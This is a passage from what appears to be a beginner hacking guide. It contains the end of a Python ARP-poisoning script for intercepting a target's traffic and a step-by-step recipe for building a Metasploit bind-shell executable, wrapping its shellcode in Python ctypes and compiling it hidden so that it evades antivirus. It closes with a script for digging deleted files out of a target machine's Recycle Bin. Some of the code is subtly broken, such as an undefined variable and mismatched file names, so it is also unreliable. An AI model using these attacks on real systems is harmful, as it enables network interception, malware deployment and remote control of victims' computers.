
os.kill(os.getpid(), signal.SIGINT)
def get_mac(ip_address):
    responses, unanswered = srp(Ether(dst="ff:ff:ff:ff:ff:ff")/ARP(pdst=ip_address),
                                timeout=2, retry=10)
    # return the MAC address from a response
    for s, r in responses:
        return r[Ether].src
    return None

def poison_target(gateway_ip, gateway_mac, target_ip, target_mac):
    poison_target = ARP()
    poison_target.op = 2
    poison_target.psrc = gateway_ip
    poison_target.pdst = target_ip
    poison_target.hwdst = target_mac
    poison_gateway = ARP()
    poison_gateway.op = 2
    poison_gateway.psrc = target_ip
    poison_gateway.pdst = gateway_ip
    poison_gateway.hwdst = gateway_mac
    print "[*] Beginning the ARP poison. [CTRL-C to stop]"
    while True:
        try:
            send(poison_target)
            send(poison_gateway)
            time.sleep(2)
        except KeyboardInterrupt:
            restore_target(gateway_ip, gateway_mac, target_ip, target_mac)
            print "[*] ARP poison attack finished."
            return

## Chapter 11: Other Nifty Hacks to Try

### Prevent Detection by Antivirus

An antivirus software is designed to detect suspicious files in your system, such as viruses and malwares. However, being able to modify the contents of a malware will enable you to bypass antivirus detection.

In this hack, you will be able to learn how to create a malicious code using a Kali Linux component called Metasploit. This program can generate malware, but most of the antivirus companies can easily recognize content written by this software when they are released into a computer as they are written originally. In order to create an antivirus-proof malware, you will need to tweak the malware that you will create using software.

### Create Your Malicious Program

Pull up Kali Linux and launch a terminal. Run this command:

```
msfpayload -l | more
```

Doing so will display exploits that are available for you to use, such as the following:

![](img/e2503b888eca150d659fb479fe9e4b80_83_0.png)

If you want to bind a shell in order to create a port listener, execute a command in a targeted port, and create your own remote control, enter these commands in the Kali Linux terminal:

```
msfpayload windows/shell_bind_tcp X > shell.exe
```

```
ls -l shell.exe
```

You will get the following output, which shows that Metasploit has created an executable file named shell.exe, which is your malware:

![](img/e2503b888eca150d659fb479fe9e4b80_83_1.png)

Of course, any sensible antivirus software will realize that this is an insecure file which may compromise a target's computer.

### Test Your Malware

To see that the .exe file that you have created is recognized as a malware, transfer it to another computer that has an antivirus program via a USB, email, or drag it onto the desktop to copy. Almost immediately, the antivirus installed will catch it, and detect it like this:

![](img/e2503b888eca150d659fb479fe9e4b80_84_0.png)

Now, if you are going to turn off the antivirus software and run the malware, the command line will display something like this:

![](img/e2503b888eca150d659fb479fe9e4b80_84_1.png)

When this happens, you can actually control the Windows machine where the malware is installed using another computer.

To stop the malware, end the shell.exe file in Task Manager or restart the PC.

### Edit the Malware Using Python

Since your antivirus program can detect the malware you created, you need to edit the malware code in order for it to bypass your computer's security. To do that, pull up Kali Linux and type this command string in the terminal:

```
msfpayload windows/shell_bind_tcp C
```

You will see the code for the exploit that you previously ran to be in hexadecimal code. What you need to do is to compile this code into an .exe file. To do this, all you need to do is input this command string in a Kali Linux terminal:

```
msfpayload windows/shell_bind_tcp C > shell
```

```
ls -l shell.py
```

Upon entering this code, Kali Linux will generate a file which looks like this:

![](img/e2503b888eca150d659fb479fe9e4b80_84_2.png)

This code is in C language, which means that you will need to add some lines. To do that, enter this command string in the Kali Linux terminal:

```
nano shell.py
```

You will get a text editor with this code:

![](img/e2503b888eca150d659fb479fe9e4b80_85_0.png)

Import the system's library code that will enable you to run C programs from Python. To do that, add the following line at the beginning of the code:

```
from ctypes import *
```

Add the following to the beginning of the initial hexadecimal code line:

```
shellcode = (
```

After that, remove the following line:

```
unsigned char buf[]
```

Your code in the nano text editor should appear like this:

![](img/e2503b888eca150d659fb479fe9e4b80_86_0.png)

Scroll down and find the semicolon located near the end of the script. Add a closing parenthesis before it. After doing so, add the following lines at the end of the code:

```
memorywithshell = create_string_buffer(shellcode, len(shellcode))
shell = cast(memorywithshell, CFUNCTYPE(c_void_p))
shell()
```

You should see this on your screen after doing so:

![](img/e2503b888eca150d659fb479fe9e4b80_86_1.png)

To save your file, press Ctrl + X, and then press Y at the prompt. Enter to proceed saving your modified file.

## Compile the Malware and Run It

In order to run the modified malware, you will need to compile it first. To do that, pull up a command prompt and then run this command string:

```
pyinstaller --onefile --noconsole shell.py
```

This will create a new folder that is named “dist”. This folder will have the modified malware inside it named as shell.exe. To run the malware, all you need is to open the folder and double-click on the shell.exe file.

The Windows Firewall might block some of the program’s features since it will attempt to connect to a remote server. Bypass that by selecting Allow Access. After doing so, pull up the command prompt and then run:

```
netstat -an | findstr 4444
```

This will pull up a listening port, which looks like this:

![](img/e2503b888eca150d659fb479fe9e4b80_87_0.png)

To stop the listener, simply pull up the Task Manager and end the processes named shell.exe.

Check with your antivirus if the malware that you have just created can still be detected. It should bypass most of the known antivirus programs out there.

## Retrieve Deleted Items in Recycle Bin

As you already know, the Recycle Bin in Windows OS is used as a special folder that serves as storage for files that a user deletes. These files are marked to be erased from the hard drive, but they are not actually removed. In older Windows operating systems (Windows 98 and older), these files are stored in the directory C:\Recycled, and subsequent operating systems until Windows XP store these files in a directory named C:\Recycler. If you are using Windows 7 and Vista, your files are stored at a directory named C:\$Recycle.Bin.

If you empty your Recycle Bin, you may think that all the files that are moved there are completely gone. However, there are situations wherein you may want to recover files that you accidentally deleted from the Recycled Bin, or you may want to go dumpster diving and recover important documents that were deleted from a target computer. This code will help you do all these things.

### Create a Module To Help Find Deleted Files

Of course, you will want to write a script that will be independent of the operating system, which will make it useful to hack a different operating system. To do that, you will want to write a function that will run a test against all possible directories that contains delete files in an operating system, and then return with the information that contains the directory that exists on the operating system that you wish to exploit:

```
import os
def returnDir():
    dirs=["C:\\Recycler\\","C:\\Recycled","C:\\$Recycle.Bin\\"]
    for recycle in dirs:
        if os.path.isdir(recycleDir):
            return recycleDir
    return None
```

Once you manage to find the targeted Recycle Bin directory, the next thing that you want to do is to look at the contents. Take a look at the found directory:

```
C:\>RECYCLER\dir /a
 Volume in drive C has no label.
 Volume Serial Number is BB2A-6E93
 Directory of C:\RECYCLER
04/12/2011  09:24 AM    <DIR>          .
04/12/2011  09:24 AM    <DIR>          ..
04/12/2011  09:24 AM    <DIR>          S-1-5-21-1275210071-1715567821-725345543-1005
04/12/2011  09:20 AM    <DIR>          S-1-5-21-1275210071-1715567821-725345543-500
            0 File(s)              0 bytes
            4 Dir(s)  30,700,670,976 bytes free
```

You will notice the strings S-1-5-21-1275210071-1715567821-725345543- which ends with either 500 or 1005. These strings represent the user accounts on the targeted machine. Now, you will want to identify these user accounts and find out which of the user accounts you will want to retrieve the deleted items from.
